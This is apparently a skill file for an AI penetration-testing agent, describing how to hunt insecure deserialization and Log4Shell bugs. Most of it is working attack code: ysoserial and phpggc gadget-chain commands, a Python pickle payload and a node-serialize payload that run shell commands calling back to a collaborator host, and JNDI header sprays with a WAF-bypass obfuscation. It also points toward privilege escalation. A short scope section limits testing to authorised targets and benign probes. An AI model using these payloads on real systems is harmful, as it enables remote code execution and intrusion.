---
name: hunt-deserialization
description: >
  Use when testing Java serialized objects (rO0A / AC ED 00 05, Apache Shiro rememberMe), PHP unserialize() or phar:// wrappers, Python pickle or unsafe yaml.load() (CVE-2017-18342), Node node-serialize (CVE-2017-5941), .NET BinaryFormatter/ViewState without MAC, Ruby Marshal.load, or JNDI/Log4Shell interpolation. Do not use for JSON prototype pollution (use hunt-api-misconfig) or direct shell command injection (use hunt-rce).
---

# Insecure Deserialization Testing

## Objective

Identify and verify insecure deserialization and JNDI-lookup vulnerabilities across Java, PHP, Python, .NET, Node.js, and Ruby using OOB and benign output proof.

## When To Use

- Endpoints accepting serialized cookies/bodies (`rO0A`, `rememberMe=`, `O:8:"stdClass"`, `\x80\x04` pickle, unsigned `__VIEWSTATE`, `phar://`, `yaml.load`, `${jndi:...}`).
- **Do NOT use when** testing JSON `__proto__` prototype pollution (use `hunt-api-misconfig`) or shell command injection (use `hunt-rce`).

## Workflow Steps

### HUNT-DESERIALIZATION — Insecure Deserialization

## Crown Jewel Targets

Deserialization bugs are almost always Critical — they lead directly to RCE without prerequisite conditions.

**Highest-value chains:**
- **Java ysoserial gadget chains** — CommonsCollections, Spring, JNDI, Groovy gadgets → full OS command execution
- **PHP Object Injection** — `__wakeup` / `__destruct` magic methods → file write / RCE
- **Python pickle** — `pickle.loads(attacker_data)` → `__reduce__` → `os.system('id')`
- **.NET BinaryFormatter** — TypeConfuseDelegate gadget chain → RCE
- **Ruby Marshal.load** — Gem::Requirement, Gem::Installer gadgets → RCE
- **JNDI injection** — Log4Shell pattern: `${jndi:ldap://attacker/a}` → class load → RCE

---

## Attack Surface Signals

### Detection Patterns
```bash
### Java serialized objects start with AC ED 00 05 (hex) or rO0A (base64)
echo "rO0ABXQ=" | base64 -d | xxd | head -1  # shows: ac ed 00 05

### PHP serialization: O:8:"stdClass":0:{}
### Python pickle: starts with \x80\x04 (protocol 4) or \x80\x02

### Apache Shiro: rememberMe cookie present
curl -sI https://$TARGET/ | grep -i "Set-Cookie.*rememberMe"

### Log4j: test user-controlled fields for JNDI interpolation
curl -H 'User-Agent: ${jndi:dns://COLLAB_HOST/a}' https://$TARGET/
```

### Header / Cookie Signals
```
Content-Type: application/x-java-serialized-object
Cookie containing rO0= prefix (Java base64 serialized)
Cookie: rememberMe= (Apache Shiro)
Cookie: _VIEWSTATE (ASP.NET ViewState without encryption)
Endpoints: /remoting/, /invoker/, /jmx-console/, /wls-wsat/
```

---

## Step-by-Step Hunting Methodology

### Phase 1 — Java Deserialization (ysoserial)
```bash
### Install ysoserial
wget https://github.com/frohoff/ysoserial/releases/latest/download/ysoserial-all.jar

### Generate OOB detection payload
java -jar ysoserial-all.jar CommonsCollections6 \
  'curl http://COLLAB_HOST/ysoserial' | base64 -w0

### Send as body or cookie
java -jar ysoserial-all.jar CommonsCollections6 'id > /tmp/pwned' | base64 | \
  curl -s https://$TARGET/wls-wsat/CoordinatorPortType \
    -H "Content-Type: application/x-java-serialized-object" \
    --data-binary @-

### Apache Shiro exploit (default AES key)
python3 shiro_exploit.py -u https://$TARGET/ -c "id"
```

### Phase 2 — PHP Object Injection
```bash
### Find unserialize() calls in source
grep -r "unserialize(" --include="*.php" .

### Inject test: O:8:"stdClass":1:{s:4:"test";s:5:"value";}
### Send in cookie, POST param, or hidden form field
### If error changes → deserialization confirmed

### Craft gadget chain using phpggc
git clone https://github.com/ambionics/phpggc
php phpggc -l  # list chains
php phpggc Laravel/RCE5 system id | base64
```

### Phase 3 — Python Pickle
```bash
### Generate OOB payload
python3 -c "
import pickle, os, base64
class Exploit(object):
    def __reduce__(self):
        return (os.system, ('curl http://COLLAB_HOST/pickle-rce',))
print(base64.b64encode(pickle.dumps(Exploit())).decode())
"

### Send as cookie or POST body
curl -s https://$TARGET/api/load-model \
  -H "Content-Type: application/octet-stream" \
  --data-binary @payload.pkl
```

### Phase 3b — PHP phar://, Python YAML, Node deserialization
- **PHP phar:// (no `unserialize()` call)** — any filesystem function (`file_exists`/`fopen`/`getimagesize`) on a `phar://` path deserializes the archive metadata -> object injection with zero `unserialize()` in code.
  ```bash
  phpggc -p phar -o poly.jpg Monolog/RCE1 system id   # valid-image + phar polyglot
  # then reach  phar://uploads/poly.jpg/x  via any fs call
  ```
- **Python `yaml.load()` (CVE-2017-18342)** — pre-5.1 default-unsafe:
  `!!python/object/apply:os.system ['curl http://$COLLAB/yaml']`
- **Node `node-serialize` (CVE-2017-5941)** — IIFE marker in any field passed to `unserialize()`:
  `{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://$COLLAB/node')}()"}`

### Phase 4 — .NET ViewState
```bash
### Check if ViewState is unsigned (MAC disabled)
### Look for __VIEWSTATE in HTML source without __VIEWSTATEMAC

### YSoSerial.Net
dotnet YSoSerial.exe -f BinaryFormatter -g TypeConfuseDelegate \
  -c "cmd /c curl http://COLLAB_HOST/viewstate-rce" -o base64
```

### Phase 5 — Log4Shell / JNDI
```bash
### Test all user-controlled inputs
COLLAB="COLLAB_HOST"
for HEADER in "User-Agent" "X-Forwarded-For" "Referer" "X-Api-Version" "Accept-Language"; do
  curl -s https://$TARGET/ -H "$HEADER: \${jndi:dns://$COLLAB/$HEADER}" &
done

### Test POST body fields
curl -s -X POST https://$TARGET/api/login \
  -H "Content-Type: application/json" \
  -d "{\"username\": \"\${jndi:ldap://$COLLAB/a}\"}"
```

### Phase 6 — Ruby Marshal
```bash
### Look for Marshal.load in source
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .

### Gem::Requirement gadget chain via marshalable objects
### Use ruby-advisory-db gadgets
```

---

## Chain Table

| Deserialization signal | Chain to | Impact |
|-----------------------|----------|--------|
| Any deser RCE | /etc/passwd + id output | Prove arbitrary command execution |
| RCE as low-privilege user | Find SUID binaries / sudo rules | Privilege escalation → root |
| Blind RCE (OOB callback) | DNS callback → confirm exec | Sufficient for Critical PoC |
| Log4Shell | LDAP → JNDI → class load | Full RCE on JVM process |

---

## Automation
```bash
### OOB listener
interactsh-client -v -n 5

### JNDI exploit kit
git clone https://github.com/pimps/JNDI-Exploit-Kit
```

---

## Validation

✅ DNS/HTTP callback from COLLAB host: blind deserialization confirmed
✅ Command output in response: full RCE confirmed

**Severity:** Almost always **Critical** — RCE with server process privileges.

<!-- VULNIX-ADDED: Java URLDNS low-noise gadget pre-check & Log4j nested lookup WAF bypass (${lower:...}) -->
### Java `URLDNS` Low-Noise Pre-Check & Log4j Nested Lookup Evasion
- **Java `URLDNS` pre-check**: Before firing `CommonsCollections` RCE chains (which fail if specific library versions are absent from classpath), send `ysoserial URLDNS "http://urldns.<collab>"`—`URLDNS` uses only standard JDK classes (`java.util.HashMap` + `java.net.URL`), cleanly proving Java deserialization even when RCE gadgets differ.
- **Log4Shell WAF bypass**: When `${jndi:ldap://` is blocked, test nested lookup obfuscation `${${lower:j}ndi:${lower:d}ns://<collab>/a}`.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **OOB Execution or Benign Output Proof**: A serialization stack trace or `500` proves parsing only, NOT exploitable RCE. Prove execution via unique Collaborator DNS/HTTP/LDAP interaction (distinguishing `URLDNS` class-loading from `Runtime.exec`) or benign command output (`id`, `whoami`).
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Never upload persistent shells or run destructive OS commands in production; use DNS/HTTP OOB pings or read-only `id` checks only.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Detects serialized object markers (`rO0AB`, `H4sI`, `O:4:`, `__VIEWSTATE`, pickle, YAML) across cookies, headers, and API bodies.
- **test-agent:** Tests safe DNS/HTTP Collaborator OOB probes, dual-parser differential checks, and benign gadget/version fingerprinting without destructive RCE.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: Insecure Java Deserialization (Apache Shiro Default Key) (CWE-502)
- **Endpoint/Target**: `GET /api/v1/dashboard` (`Cookie: rememberMe=...`)
- **Evidence**: `rememberMe=test` returned `rememberMe=deleteMe`. Encrypting a `ysoserial CommonsCollections6` OOB `curl` payload with the default Shiro AES key triggered an inbound HTTP callback `/shiro-oob-9182` from the target server IP.
- **Severity**: Critical (CVSS 9.8) — Unauthenticated RCE via deserialization.
- **Reproduction Steps**:
  1. Confirm `Cookie: rememberMe=test` returns `Set-Cookie: rememberMe=deleteMe`.
  2. Send encrypted `CommonsCollections6` OOB payload in `rememberMe` and observe Collaborator hit.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
